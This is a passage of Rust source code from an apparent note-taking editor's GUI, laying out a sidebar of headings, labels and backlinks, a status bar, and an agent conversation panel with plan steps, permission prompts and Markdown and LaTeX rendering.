        // Each is laid out and then measured, a picture being as wide as
        // its typeface makes it: the button is put round what is there,
        // with as much to the left of it as to the right, and as much
        // above as below.
        let mut placed: Vec<(Rect, Command)> = Vec::new();
        for labels in tries {
            let mut text = " ".to_owned();
            let (mut spans, mut ranges) = (Vec::new(), Vec::new());
            for (label, command) in &labels {
                let start = text.len();
                text.push_str(label);
                spans.push((start..text.len(), self.theme.text));
                ranges.push((start..text.len(), *command));
                text.push_str("   ");
            }
            let line = styled_line(text, &attrs, &spans);
            set_lines(
                &mut self.side_tools,
                fonts,
                metrics,
                None,
                Wrap::None,
                vec![line],
            );
            placed.clear();
            for (range, command) in ranges {
                if let Some((x, w)) = span_extent(&self.side_tools, range) {
                    let rect = [
                        (inner + x - cell).round(),
                        tools_top,
                        (inner + x + w + cell).round(),
                        tools_top + row,
                    ];
                    placed.push((rect, command));
                }
            }
            let end = placed.last().map_or(inner, |(rect, _)| rect[2] + cell);
            if end + gear <= edge || labels.is_empty() {
                break;
            }
        }
        let mut across = inner;
        for (rect, command) in placed {
            let color = if self.pointed(&rect) {
                self.theme.panel_selected
            } else {
                self.theme.panel
            };
            round_quad(
                &mut self.quads,
                &mut self.rounds,
                Quad {
                    x: rect[0],
                    y: rect[1],
                    w: rect[2] - rect[0],
                    h: rect[3] - rect[1],
                    color,
                },
                round,
            );
            self.chrome_targets.push((rect, Target::Command(command)));
            across = rect[2] + cell;
        }
        if across + gear <= edge {
            let rect = [across, tools_top, across + gear, tools_top + row];
            let hot = self.pointed(&rect);
            let (color, ink) = match hot {
                true => (self.theme.panel_selected, self.theme.text),
                false => (self.theme.panel, self.theme.status_text),
            };
            round_quad(
                &mut self.quads,
                &mut self.rounds,
                Quad {
                    x: rect[0],
                    y: rect[1],
                    w: gear,
                    h: rect[3] - rect[1],
                    color,
                },
                round,
            );
            let size = (15.0 * scale).round().max(9.0) as u32;
            let picture = self
                .frame_glyphs
                .entry((FrameGlyph::Gear, size, ink))
                .or_insert_with(|| Arc::new(frame_glyph(FrameGlyph::Gear, size, 1, ink)))
                .clone();
            self.chrome_images.push(Image {
                picture,
                x: (rect[0] + (gear - size as f32) / 2.0).round(),
                y: (rect[1] + (rect[3] - rect[1] - size as f32) / 2.0).round(),
                clip: rect,
            });
            self.chrome_targets
                .push((rect, Target::Command(Command::Settings)));
        }

        // The rows under them, a section at a time.
        let mut rows: Vec<SideRow> = Vec::new();
        let item = |text: String, color: Rgba, target: Option<Target>| SideRow::Item {
            text,
            color,
            target,
            current: false,
            chip: None,
        };
        let current = outline
            .iter()
            .rposition(|heading| heading.line <= cursor_line);
        rows.push(SideRow::Header("IN THIS NOTE", outline.len()));
        if outline.is_empty() {
            rows.push(item("no headings".to_owned(), self.theme.dim, None));
        }
        for (index, heading) in outline.iter().enumerate() {
            let indent = "  ".repeat((heading.level as usize).saturating_sub(1));
            rows.push(SideRow::Item {
                text: format!("{indent}{}", heading.text),
                color: self.theme.text,
                target: Some(Target::Heading(heading.line)),
                current: Some(index) == current,
                chip: None,
            });
        }

        if !labels.is_empty() {
            rows.push(SideRow::Gap);
            rows.push(SideRow::Header("LABELS", labels.len()));
            for label in labels {
                let (ink, back) =
                    self.theme.labels[label_color(label) as usize % self.theme.labels.len()];
                rows.push(SideRow::Item {
                    text: format!(" {label} "),
                    color: ink,
                    target: Some(Target::Label(label.clone())),
                    current: false,
                    chip: Some(back),
                });
            }
        }

        // One row per note that links here, however many links it has.
        let mut linking: Vec<&folio_core::NotePath> = Vec::new();
        for link in &panel.backlinks {
            if !linking.contains(&&link.path) {
                linking.push(&link.path);
            }
        }
        rows.push(SideRow::Gap);
        rows.push(SideRow::Header("LINKED FROM", linking.len()));
        for from in linking {
            let text = format!("\u{2190} {}", from.stem());
            rows.push(item(
                text,
                self.theme.text,
                Some(Target::Note(from.to_string())),
            ));
        }

        rows.push(SideRow::Gap);
        rows.push(SideRow::Header("ALL NOTES", panel.notes.len()));
        folder_rows(panel, "", 0, path, &self.theme, &mut rows);

        // Laid out as one column of text that scrolls under the buttons.
        let list_top = (tools_top + row + inner * 0.7).round();
        let visible = (top + height - list_top).max(row);
        self.side_list_top = list_top;
        self.side_content = rows.len() as f32 * row + inner;
        self.side_scroll = self
            .side_scroll
            .clamp(0.0, (self.side_content - visible).max(0.0))
            .round();
        let mut lines = Vec::with_capacity(rows.len());
        for (index, side_row) in rows.iter().enumerate() {
            let y = list_top + index as f32 * row - self.side_scroll;
            let rect = [0.0, y, width - border, y + row];
            let showing = y + row > list_top && y < top + height;
            match side_row {
                SideRow::Gap => lines.push(styled_line(String::new(), &attrs, &[])),
                SideRow::Header(title, count) => {
                    // A band across the panel, with how many are under it.
                    if showing {
                        self.quads.push(Quad {
                            x: 0.0,
                            y: y.max(list_top),
                            w: rect[2],
                            h: row - (list_top - y).max(0.0),
                            color: self.theme.panel,
                        });
                    }
                    let text = if *count > 0 {
                        format!("{title}  {count}")
                    } else {
                        (*title).to_owned()
                    };
                    let spans = [
                        (0..title.len(), self.theme.status_text),
                        (title.len()..text.len(), self.theme.dim),
                    ];
                    lines.push(styled_line(text, &bold, &spans));
                }
                SideRow::Item {
                    text,
                    color,
                    target,
                    current,
                    chip,
                } => {
                    let clickable = target.is_some() && showing && rect[3] > list_top;
                    // (No further down than the panel goes: under it is the
                    // status line, which is not a row of this.)
                    let clipped = [
                        rect[0],
                        rect[1].max(list_top),
                        rect[2],
                        rect[3].min(top + height),
                    ];
                    if *current && showing {
                        self.quads.push(Quad {
                            x: 0.0,
                            y: clipped[1],
                            w: rect[2],
                            h: clipped[3] - clipped[1],
                            color: self.theme.panel_selected,
                        });
                        self.quads.push(Quad {
                            x: 0.0,
                            y: clipped[1],
                            w: (3.0 * scale).round(),
                            h: clipped[3] - clipped[1],
                            color: self.theme.accent,
                        });
                    } else if clickable && self.pointed(&clipped) {
                        self.quads.push(Quad {
                            x: 0.0,
                            y: clipped[1],
                            w: rect[2],
                            h: clipped[3] - clipped[1],
                            color: self.theme.panel,
                        });
                    }
                    if let (Some(back), true) = (chip, showing && y >= list_top) {
                        // (As wide as the label, or as the panel has room.)
                        let most = rect[2] - (inner + cell) - (4.0 * scale).round();
                        let w = (text.chars().count() as f32 * cell).min(most.max(0.0));
                        round_quad(
                            &mut self.quads,
                            &mut self.rounds,
                            Quad {
                                x: inner + cell,
                                y: y + 2.0 * scale,
                                w,
                                h: row - 5.0 * scale,
                                color: *back,
                            },
                            (4.0 * scale).round(),
                        );
                    }
                    if let (Some(target), true) = (target, clickable) {
                        self.chrome_targets.push((clipped, target.clone()));
                    }
                    let shown = format!(" {text}");
                    let ink = if *current { self.theme.accent } else { *color };
                    let spans = [(0..shown.len(), ink)];
                    lines.push(styled_line(shown, &attrs, &spans));
                }
            }
        }
        set_lines(&mut self.side, fonts, metrics, None, Wrap::None, lines);
        // Its edge, drawn last so that nothing in the panel covers it.
        self.quads.push(Quad {
            x: width - border,
            y: top,
            w: border,
            h: height,
            color: self.theme.panel_border,
        });
    }

    #[allow(clippy::too_many_arguments)]
    fn layout_status(
        &mut self,
        fonts: &mut FontSystem,
        editor: &Editor,
        path: &str,
        problem: Option<&str>,
        (connected, talking): (bool, bool),
        pad: f32,
        height: f32,
    ) {
        let words = self.word_count(editor, path);
        let lines = written_lines(editor.rope());
        let running = self.running.clone();
        // A Typst package that is on its way, for whatever wanted it.
        let fetched = self.renderer.fetching();
        let theme = &self.theme;
        let font_px = self.small_px();
        let line_px = self.small_line_px();
        let bar_top = self.height - height;
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let metrics = Metrics::new(font_px, line_px);

        self.quads.push(Quad {
            x: 0.0,
            y: bar_top,
            w: self.width,
            h: height,
            color: theme.status_background,
        });

        // Right: keys typed so far, cursor position, connection; and how
        // long the note is, where there is room to say so.
        let (line, col) = editor.line_col();
        let count = |number: usize, one: &str| {
            format!("{number} {one}{}", if number == 1 { "" } else { "s" })
        };
        // At the far end, the way into everything for a pointer; and
        // before it, room for the gear that is the way into the settings.
        let menu = match icon_font() {
            Some(_) => format!("       {}Menu", iconed(Icon::Menu)),
            None => "       \u{2261} Menu".to_owned(),
        };
        let right_side = |counted: bool| {
            let mut right = String::new();
            let mut spans = Vec::new();
            let mut push = |text: &str, color: Rgba| {
                let start = right.len();
                right.push_str(text);
                spans.push((start..right.len(), color));
            };
            if !editor.pending_keys().is_empty() && editor.prompt().is_none() {
                push(&format!("{}   ", editor.pending_keys()), theme.accent);
            }
            if let Some(language) = &running {
                push(&format!("running {language}\u{2026}   "), theme.accent);
            }
            if let Some(package) = &fetched {
                push(&format!("fetching {package}\u{2026}   "), theme.accent);
            }
            if !connected {
                push("offline   ", theme.warning);
            }
            if counted {
                let length = format!("{}  {}   ", count(words, "word"), count(lines, "line"));
                push(&length, theme.dim);
            }
            push(&format!("{}:{}", line + 1, col + 1), theme.status_text);
            push(&menu, theme.status_text);
            (right, spans)
        };

        // Left: the prompt being typed, or a message, or mode and path.
        let (label, label_color) = match (talking, editor.keymap(), editor.mode()) {
            // The keys are an agent's: the note is not what is typed in.
            (true, ..) => (" AGENT ", theme.accent),
            // Or a terminal's.
            _ if self.terminal.has_keys => (" TERMINAL ", theme.accent),
            // Or a page of output's.
            _ if self.in_output => (" OUTPUT ", theme.accent),
            (_, Keymap::Plain, _) => ("", theme.mode_insert),
            (_, _, Mode::Normal) => (" NORMAL ", theme.mode_normal),
            // (Typing over what is there is typing: the editor calls it
            // Insert mode, and says by itself that it is this kind.)
            (_, _, Mode::Insert) if editor.replacing() => (" REPLACE ", theme.mode_insert),
            (_, _, Mode::Insert) => (" INSERT ", theme.mode_insert),
            (_, _, Mode::Visual) => (" VISUAL ", theme.mode_visual),
            (_, _, Mode::VisualLine) => (" V-LINE ", theme.mode_visual),
        };
        let cell = ADVANCE_EM * font_px;
        let left_x = (pad * 0.5).round();
        let prompt = editor.prompt().map(|(kind, text)| format!("{kind}{text}"));
        // What is said after the mode: something to be told, or where the
        // note is.
        let (said, said_ink, is_path) = match (editor.message(), problem) {
            (Some(message), _) => (message.to_owned(), theme.warning, false),
            // What is wrong where the cursor is.
            (None, Some(problem)) => (problem.to_owned(), theme.warning, false),
            (None, None) => (path.to_owned(), theme.status_text, true),
        };
        let lead = match label.is_empty() {
            true => 0,
            false => label.chars().count() + 2,
        };
        let wanted = match &prompt {
            Some(prompt) => prompt.chars().count() + 1,
            None => lead + said.chars().count(),
        };
        // The right-hand side gives way to it: how long the note is can be
        // done without while something is being said.
        let (mut right_width, mut room) = (0.0, 0);
        for counted in [true, false] {
            let (right, spans) = right_side(counted);
            set_lines(
                &mut self.status_right,
                fonts,
                metrics,
                None,
                Wrap::None,
                vec![styled_line(right, &attrs, &spans)],
            );
            right_width = (self.status_right.layout_runs().next()).map_or(0.0, |run| run.line_w);
            let free = self.width - pad * 0.5 - right_width - 8.0 * self.scale - left_x;
            room = (free / cell).floor().max(0.0) as usize;
            if wanted <= room {
                break;
            }
        }
        // And what still does not fit is cut to the room there is, with a
        // mark that it was: a message at its end, and where the note is at
        // its start, since it is the note's own name that tells it apart.
        let fit = room.saturating_sub(lead);
        let long = said.chars().count();
        let said = match long > fit && prompt.is_none() {
            false => said,
            true if is_path => {
                let kept: String = said.chars().skip(long + 1 - fit.max(1)).collect();
                format!("\u{2026}{kept}")
            }
            true => {
                let kept: String = said.chars().take(fit.saturating_sub(1)).collect();
                format!("{kept}\u{2026}")
            }
        };
        let mut left = String::new();
        let mut spans = Vec::new();
        let mut push = |text: &str, color: Rgba, into: &mut String| {
            let start = into.len();
            into.push_str(text);
            spans.push((start..into.len(), color));
        };
        let mut badge = 0..0;
        match &prompt {
            Some(prompt) => push(prompt, theme.text, &mut left),
            None => {
                if !label.is_empty() {
                    push(label, theme.status_background, &mut left);
                    badge = 0..left.len();
                    push("  ", theme.status_text, &mut left);
                }
                push(&said, said_ink, &mut left);
            }
        }
        let mut said = styled_line(left, &attrs, &spans);
        // The mark of the mode is in bold: it is small, and its letters
        // are the other way about from every letter round it (dark on
        // light in a dark theme), which makes them look slighter than they
        // are.
        if !badge.is_empty() {
            let ink = to_color(theme.status_background);
            let mut styles = said.attrs_list().clone();
            styles.add_span(
                badge.clone(),
                &attrs.clone().color(ink).weight(Weight::BOLD),
            );
            said.set_attrs_list(styles);
        }
        set_lines(
            &mut self.status_left,
            fonts,
            metrics,
            None,
            Wrap::None,
            vec![said],
        );
        let left_width = self
            .status_left
            .layout_runs()
            .next()
            .map_or(0.0, |run| run.line_w);
        // A line being typed that is longer than there is room for goes
        // out at its start, so that its end, where the typing is, is seen.
        let over = match prompt.is_some() {
            true => (left_width + cell - room as f32 * cell).max(0.0).round(),
            false => 0.0,
        };
        self.status_left_x = left_x - over;
        self.status_right_x = (self.width - pad * 0.5 - right_width).round();
        self.status_text_y = (bar_top + (height - line_px) / 2.0).round();
        let button = [
            self.width - pad * 0.5 - 7.0 * ADVANCE_EM * font_px,
            bar_top,
            self.width,
            bar_top + height,
        ];
        if self.pointed(&button) {
            self.quads.push(Quad {
                x: button[0],
                y: button[1],
                w: button[2] - button[0],
                h: height,
                color: theme.panel_selected,
            });
        }
        self.chrome_targets.push((button, Target::Menu));
        // Beside it, the settings: a gear.
        let slot = [button[0] - 3.5 * cell, bar_top, button[0], bar_top + height];
        let hot = self.pointed(&slot);
        if hot {
            self.quads.push(Quad {
                x: slot[0],
                y: slot[1],
                w: slot[2] - slot[0],
                h: height,
                color: theme.panel_selected,
            });
        }
        let size = (15.0 * self.scale).round().max(9.0) as u32;
        let ink = match hot {
            true => theme.text,
            false => theme.status_text,
        };
        let picture = self
            .frame_glyphs
            .entry((FrameGlyph::Gear, size, ink))
            .or_insert_with(|| Arc::new(frame_glyph(FrameGlyph::Gear, size, 1, ink)))
            .clone();
        self.chrome_images.push(Image {
            picture,
            x: (slot[0] + (slot[2] - slot[0] - size as f32) / 2.0).round(),
            y: (bar_top + (height - size as f32) / 2.0).round(),
            clip: slot,
        });
        self.chrome_targets
            .push((slot, Target::Command(Command::Settings)));

        if let Some((x, w)) = span_extent(&self.status_left, badge) {
            // The mode label sits on a block of its colour.
            round_quad(
                &mut self.quads,
                &mut self.rounds,
                Quad {
                    x: self.status_left_x + x,
                    y: self.status_text_y - 2.0 * self.scale,
                    w,
                    h: line_px + 4.0 * self.scale,
                    color: label_color,
                },
                (3.0 * self.scale).round(),
            );
        }
        if editor.prompt().is_some() {
            // A caret at the end of the prompt.
            self.quads.push(Quad {
                x: self.status_left_x + left_width,
                y: self.status_text_y,
                w: ADVANCE_EM * font_px,
                h: line_px,
                color: theme.cursor,
            });
        }
    }

    /// The conversation with an agent, in a panel down the right-hand side:
    /// what it is and whether it is busy, what it means to do, what was said
    /// and done, what it is asking leave for, and what is being typed to it.
    fn layout_agent(&mut self, fonts: &mut FontSystem, talk: Option<&Talk>, status_height: f32) {
        self.agent_text.clear();
        let Some(talk) = talk.filter(|_| self.agent_width > 0.0) else {
            return;
        };
        let scale = self.scale;
        let (left, width) = (self.agent_left, self.agent_width);
        let top = self.tab_bar_height;
        let height = self.height - top - status_height;
        let border = scale.round().max(1.0);
        let inner = (12.0 * scale).round();
        let font_px = self.small_px();
        let line_px = (self.small_line_px() + 2.0 * scale).round();
        let metrics = Metrics::new(font_px, line_px);
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let bold = attrs.clone().weight(Weight::BOLD);
        let (ink, dim, accent, warning) = (
            self.theme.text,
            self.theme.dim,
            self.theme.accent,
            self.theme.warning,
        );
        let good = self.theme.code;
        let text_left = left + inner;
        let text_width = (width - 2.0 * inner).max(line_px);
        let whole = [left + border, top, left + width, top + height];

        self.quads.push(Quad {
            x: left,
            y: top,
            w: width,
            h: height,
            color: self.theme.status_background,
        });
        self.quads.push(Quad {
            x: left,
            y: top,
            w: border,
            h: height,
            color: self.theme.panel_border,
        });
        self.chrome_targets.push((whole, Target::Agent));

        // Text laid out to the panel's width, with how tall it came out.
        let lay = |fonts: &mut FontSystem, lines: Vec<BufferLine>| {
            let mut buffer = Buffer::new(fonts, metrics);
            let wrap = Wrap::WordOrGlyph;
            set_lines(&mut buffer, fonts, metrics, Some(text_width), wrap, lines);
            let tall: f32 = buffer.layout_runs().map(|run| run.line_height).sum();
            (buffer, tall)
        };

        // Along the top: what it is, and whether it is busy.
        let (state, state_ink) = match talk.status {
            Status::Starting => ("starting\u{2026}", dim),
            Status::Ready => ("ready", dim),
            Status::Working => ("working\u{2026}", accent),
            Status::Stopped => ("not running", warning),
        };
        let model = talk.setting("model").map_or("", |model| model.value_name());
        // (By the name it has in the settings, which is what it is chosen
        // by: two of them may be the same program, calling itself the same.)
        let mut header = talk.spec.clone();
        let named = header.len();
        if !model.is_empty() {
            header.push_str(&format!("  {model}"));
        }
        let modelled = header.len();
        header.push_str(&format!("   {state}"));
        let spans = [
            (0..named, ink),
            (named..modelled, dim),
            (modelled..header.len(), state_ink),
        ];
        // (On one line, and no further along it than where its buttons are.)
        let cell = ADVANCE_EM * font_px;
        let mut buffer = Buffer::new(fonts, metrics);
        let line = styled_line(header, &bold, &spans);
        set_lines(&mut buffer, fonts, metrics, None, Wrap::None, vec![line]);
        let tall = line_px;
        let named = [
            whole[0],
            whole[1],
            left + width - inner - 11.5 * cell,
            whole[3],
        ];
        // The name and the model are each a way to choose another.
        let from = (top + inner * 0.8).round();
        let choose = |start: usize, end: usize, command: Command| {
            let rect = [
                text_left + start as f32 * cell,
                from - 3.0 * scale,
                text_left + end as f32 * cell,
                from + line_px + 3.0 * scale,
            ];
            (rect, Target::Command(command))
        };
        let mut choices = vec![choose(0, talk.spec.chars().count(), Command::ChooseAgent)];
        if !model.is_empty() {
            let start = talk.spec.chars().count() + 2;
            let end = start + model.chars().count();
            choices.push(choose(start, end, Command::ChooseModel));
        }
        let mut above = (top + inner * 0.8).round();
        let placed = |y: f32, clip: [f32; 4]| Placed {
            x: text_left,
            y,
            clip,
        };
        self.agent_text.push((buffer, placed(above, named)));
        self.chrome_targets.extend(choices);
        // At the far end of that line, what puts the panel out of sight and
        // what ends the session: each to be clicked.
        let mut right = left + width - inner;
        for (word, command) in [("End", Command::StopAgent), ("Hide", Command::HideAgent)] {
            let wide = word.len() as f32 * cell;
            let rect = [
                right - wide - cell * 0.75,
                above - 3.0 * scale,
                right + cell * 0.75,
                above + line_px + 3.0 * scale,
            ];
            let over = self.pointed(&rect);
            if over {
                self.quads.push(Quad {
                    x: rect[0],
                    y: rect[1],
                    w: rect[2] - rect[0],
                    h: rect[3] - rect[1],
                    color: self.theme.panel_selected,
                });
            }
            let spans = [(0..word.len(), if over { ink } else { dim })];
            let (buffer, _) = lay(fonts, vec![styled_line(word.to_owned(), &attrs, &spans)]);
            let at = Placed {
                x: right - wide,
                y: above,
                clip: whole,
            };
            self.agent_text.push((buffer, at));
            self.chrome_targets.push((rect, Target::Command(command)));
            right -= wide + cell * 2.0;
        }
        above += tall + (inner * 0.5).round();

        // Under that: what it means to do, a step at a time.
        if !talk.plan.is_empty() {
            let steps = talk.plan.iter().take(8).map(|(step, status)| {
                let (mark, color) = match status.as_str() {
                    "completed" => ("\u{25a3}", good),
                    "in_progress" => ("\u{25b8}", accent),
                    _ => ("\u{25a1}", dim),
                };
                let text = format!("{mark} {step}");
                let spans = [(0..mark.len(), color), (mark.len()..text.len(), dim)];
                styled_line(text, &attrs, &spans)
            });
            let (buffer, tall) = lay(fonts, steps.collect());
            self.agent_text.push((buffer, placed(above, whole)));
            above += tall + (inner * 0.5).round();
        }

        // Along the bottom: what is being typed to it.
        // (With nothing typed: the one key that matters here.)
        let away = match talk.keys.talk.as_str() {
            "" => "Click to talk".to_owned(),
            keys => format!("{keys} to talk"),
        };
        let (typed, typed_ink) = match (talk.input.is_empty(), talk.focused) {
            (true, true) => ("Enter to send", dim),
            (true, false) => (away.as_str(), dim),
            (false, _) => (talk.input.as_str(), ink),
        };
        let line = format!("> {typed}");
        let spans = [(0..2, accent), (2..line.len(), typed_ink)];
        let (buffer, tall) = lay(fonts, vec![styled_line(line, &attrs, &spans)]);
        let mut below = (top + height - inner - tall).round();
        self.quads.push(Quad {
            x: left + border,
            y: below - inner * 0.5,
            w: width - border,
            h: tall + inner * 1.5,
            color: match talk.focused {
                true => self.theme.panel_selected,
                false => self.theme.panel,
            },
        });
        if talk.focused && talk.asking.is_none() {
            // A caret: where the cursor is in what is typed, or at the
            // start of the hint.
            let at = place_in(&buffer, "> ".len() + talk.caret());
            let (x, y) = match (at, talk.input.is_empty()) {
                (Some(at), false) => at,
                _ => (2.0 * ADVANCE_EM * font_px, 0.0),
            };
            self.quads.push(Quad {
                x: text_left + x,
                y: below + y + line_px * 0.1,
                w: (2.0 * scale).round(),
                h: line_px * 0.8,
                color: accent,
            });
            self.typing_at = Some(Typing {
                x: text_left + x,
                y: below + y,
                tall: line_px,
                font_px,
            });
        }
        self.agent_text.push((buffer, placed(below, whole)));
        below -= inner;

        // Above that, when it asks leave for something: what for, and the
        // answers there are, each of which can be clicked.
        if let Some(asking) = &talk.asking {
            let mut lines = Vec::new();
            let question = format!("{}?", asking.title);
            let spans = [(0..question.len(), warning)];
            lines.push(styled_line(question, &bold, &spans));
            for (index, choice) in asking.choices.iter().enumerate() {
                let text = format!("  {}  {}", index + 1, choice.name);
                let numbered = text.len() - choice.name.len();
                let spans = [(0..numbered, accent), (numbered..text.len(), ink)];
                lines.push(styled_line(text, &attrs, &spans));
            }
            let hint = "y allow   n refuse   Esc skip".to_owned();
            let spans = [(0..hint.len(), dim)];
            lines.push(styled_line(hint, &attrs, &spans));
            let (buffer, tall) = lay(fonts, lines);
            let y = (below - tall - inner * 0.5).round();
            self.quads.push(Quad {
                x: left + border,
                y: y - inner * 0.5,
                w: width - border,
                h: tall + inner,
                color: self.theme.panel,
            });
            // Each answer is on a row of its own, under the question.
            let rows: Vec<(usize, f32, f32)> = buffer
                .layout_runs()
                .map(|run| (run.line_i, run.line_top, run.line_height))
                .collect();
            for (index, _) in asking.choices.iter().enumerate() {
                let of_it = rows.iter().filter(|(line, ..)| *line == index + 1);
                let Some(first) = of_it
                    .clone()
                    .map(|(_, row_top, _)| y + row_top)
                    .reduce(f32::min)
                else {
                    continue;
                };
                let last = of_it
                    .map(|(_, row_top, tall)| y + row_top + tall)
                    .fold(first, f32::max);
                let rect = [left + border, first, left + width, last];
                if self.pointed(&rect) {
                    self.quads.push(Quad {
                        x: rect[0],
                        y: rect[1],
                        w: rect[2] - rect[0],
                        h: rect[3] - rect[1],
                        color: self.theme.panel_selected,
                    });
                }
                self.chrome_targets.push((rect, Target::AgentChoice(index)));
            }
            self.agent_text.push((buffer, placed(y, whole)));
            below = y - inner;
        }

        // Between: what was said and done, the latest at the bottom. Laid
        // out when it changes, not for every frame.
        let made = self.renderer.generation();
        let key = (
            talk.version,
            text_width as u32,
            (scale * 100.0) as u32,
            made,
        );
        if !(self.agent_said.as_ref()).is_some_and(|said| said.key == key) {
            // (Another conversation than the one laid out last is shown
            // from its end, not from as far back as that one was scrolled.
            // Each counts up from a number of its own, far from any other.)
            let another = |said: &Said| said.key.0 >> 32 != key.0 >> 32;
            if self.agent_said.as_ref().is_some_and(another) {
                self.agent_scroll = 0.0;
            }
            let (lines, marks, pictures) = self.said_lines(talk, line_px);
            let mut buffer = Buffer::new(fonts, metrics);
            let wrap = Wrap::WordOrGlyph;
            set_lines(&mut buffer, fonts, metrics, Some(text_width), wrap, lines);
            let tall: f32 = buffer.layout_runs().map(|run| run.line_height).sum();
            self.agent_said = Some(Said {
                key,
                buffer,
                tall,
                marks,
                pictures,
                placed: placed(0.0, whole),
            });
        }
        let Some(said) = self.agent_said.as_mut() else {
            return;
        };
        let room = (below - above).max(line_px);
        // Scrolled back by no more than there is to scroll back through.
        self.agent_scroll = (self.agent_scroll)
            .clamp(0.0, (said.tall - room).max(0.0))
            .round();
        let y = match said.tall <= room {
            true => above,
            false => below - said.tall + self.agent_scroll,
        }
        .round();
        let clip = [left + border, above, left + width, below];
        said.placed = placed(y, clip);
        // Math, where it has been typeset: on a line of its own, in the
        // middle of it; within a line, where room was left for it.
        for (line, room, picture) in &said.pictures {
            let (wide, tall) = (picture.width as f32, picture.height as f32);
            let mut runs = said.buffer.layout_runs().filter(|run| run.line_i == *line);
            let place = match room {
                None => runs.next().map(|run| {
                    let across = ((text_width - wide) / 2.0).max(0.0);
                    (across, run.line_top + (run.line_height - tall) / 2.0)
                }),
                Some(room) => runs.find_map(|run| {
                    let inside = |glyph: &&glyphon::LayoutGlyph| {
                        glyph.start >= room.start && glyph.end <= room.end
                    };
                    let mut glyphs = run.glyphs.iter().filter(inside);
                    let first = glyphs.next()?;
                    let end =
                        glyphs.fold(first.x + first.w, |end, glyph| end.max(glyph.x + glyph.w));
                    let baseline = picture.baseline.unwrap_or(tall * 0.75);
                    Some((
                        first.x + (end - first.x - wide) / 2.0,
                        run.line_y - baseline,
                    ))
                }),
            };
            if let Some((across, down)) = place {
                self.images.push(Image {
                    picture: picture.clone(),
                    x: (text_left + across).round(),
                    y: (y + down).round(),
                    clip,
                });
            }
        }
        // Behind code, a panel of its own; and a rule where one is drawn.
        let (code, rule) = (self.theme.panel, self.theme.panel_border);
        for run in said.buffer.layout_runs() {
            let (from, to) = (y + run.line_top, y + run.line_top + run.line_height);
            let mark = said.marks.get(run.line_i).copied().unwrap_or(Mark::None);
            if mark == Mark::None || to <= above || from >= below {
                continue;
            }
            let (from, to) = (from.max(above), to.min(below));
            match mark {
                Mark::Code => self.quads.push(Quad {
                    x: text_left - inner * 0.5,
                    y: from,
                    w: text_width + inner,
                    h: to - from,
                    color: code,
                }),
                Mark::Rule => self.quads.push(Quad {
                    x: text_left,
                    y: ((from + to) / 2.0).round(),
                    w: text_width,
                    h: border,
                    color: rule,
                }),
                Mark::None => {}
            }
        }
    }

    /// The picture of a piece of math in what an agent said, at the size of
    /// the panel's text, once it has been made. Agents write math as LaTeX.
    fn said_picture(&self, typeset: &Typeset) -> Option<Arc<Picture>> {
        let (source, display) = match typeset {
            Typeset::Math(source) => (source, false),
            Typeset::Display(source) => (source, true),
            // (Anything else is shown as it was written.)
            _ => return None,
        };
        let piece = Piece::Math {
            source: source.clone(),
            syntax: MathSyntax::Latex,
            display,
        };
        let Rgba(r, g, b, _) = self.theme.text;
        let look = Look::new([r, g, b], MATH_PT, self.small_px() * MATH_SCALE / MATH_PT);
        match self.renderer.piece(&piece, &look)? {
            Outcome::Picture(picture) => Some(picture),
            Outcome::Failed(_) | Outcome::Fetching(_) => None,
        }
    }

    /// The lines of a conversation, ready to lay out, each with what is
    /// drawn behind it, and the pictures in it. What the agent said is
    /// Markdown, and is shown as Markdown is in a note: headings, emphasis,
    /// lists, quotations, tables in columns, math typeset, code in its
    /// colours. What was said to it, and what it thought, are as written.
    #[allow(clippy::type_complexity)]
    fn said_lines(
        &self,
        talk: &Talk,
        line_px: f32,
    ) -> (
        Vec<BufferLine>,
        Vec<Mark>,
        Vec<(usize, Option<Range<usize>>, Arc<Picture>)>,
    ) {
        let attrs = Attrs::new().family(Family::Name(FONT_FAMILY));
        let (ink, dim, accent, warning) = (
            self.theme.text,
            self.theme.dim,
            self.theme.accent,
            self.theme.warning,
        );
        let (good, bad) = (self.theme.code, self.theme.error);
        let mut lines: Vec<BufferLine> = Vec::new();
        let mut marks: Vec<Mark> = Vec::new();
        let mut pictures = Vec::new();
        let font_px = self.small_px();
        let cell = ADVANCE_EM * font_px;
        let said = talk.entries.len().saturating_sub(200);
        for entry in &talk.entries[said..] {
            if !lines.is_empty() {
                lines.push(styled_line(String::new(), &attrs, &[]));
                marks.push(Mark::None);
            }
            let mut plain = |text: &str, color: Rgba, lead: &str| {
                for (index, line) in text.trim_end().split('\n').enumerate() {
                    let lead = if index == 0 { lead } else { "" };
                    let text = format!("{lead}{}", line.trim_end_matches('\r'));
                    let spans = [(0..lead.len(), accent), (lead.len()..text.len(), color)];
                    lines.push(styled_line(text, &attrs, &spans));
                    marks.push(Mark::None);
                }
            };
            match entry {
                Entry::You(text) => plain(text, ink, "\u{203a} "),
                Entry::Thought(text) => plain(text, dim, ""),
                Entry::Note(text) => plain(text, warning, ""),
                Entry::Agent(text) => {
                    let source: Vec<&str> = text
                        .trim_end()
                        .split('\n')
                        .map(|line| line.trim_end_matches('\r'))
                        .collect();
                    // A piece of math takes as many characters as its
                    // picture is wide, once there is one.
                    let room = |typeset: &Typeset| {
                        let picture = self.said_picture(typeset)?;
                        Some((picture.width as f32 / cell).ceil().max(1.0) as usize)
                    };
                    let rendered = markdown::render(&markdown::Request {
                        line: &|line| source[line].to_owned(),
                        total: source.len(),
                        lines: 0..source.len(),
                        block: Block::default(),
                        rendered: true,
                        // (Nobody is editing it: nothing is shown as written.)
                        editing: (usize::MAX, usize::MAX),
                        cursor: (usize::MAX, 0),
                        pictures: &room,
                        columns: None,
                    });
                    for shown in rendered.lines {
                        // The lines that open and close a block of code
                        // are its edges, not something to read.
                        let fence = shown.kind == LineKind::Fence;
                        let mark = match shown.kind {
                            LineKind::Fence | LineKind::Code => Mark::Code,
                            LineKind::Rule => Mark::Rule,
                            _ => Mark::None,
                        };
                        let heading = matches!(shown.kind, LineKind::Heading(_));
                        let mut base = match heading {
                            true => attrs.clone().weight(Weight::BOLD),
                            false => attrs.clone(),
                        };
                        // Room for what is typeset: a line to itself as
                        // tall as its picture, a line with math in it tall
                        // enough for the math, a line folded away none.
                        let drawn = |embed: &markdown::Embed| {
                            let picture = self.said_picture(&embed.piece)?;
                            Some((embed.shown.clone(), picture))
                        };
                        let here: Vec<_> = shown.embeds.iter().filter_map(drawn).collect();
                        match shown.kind {
                            LineKind::Collapsed => {
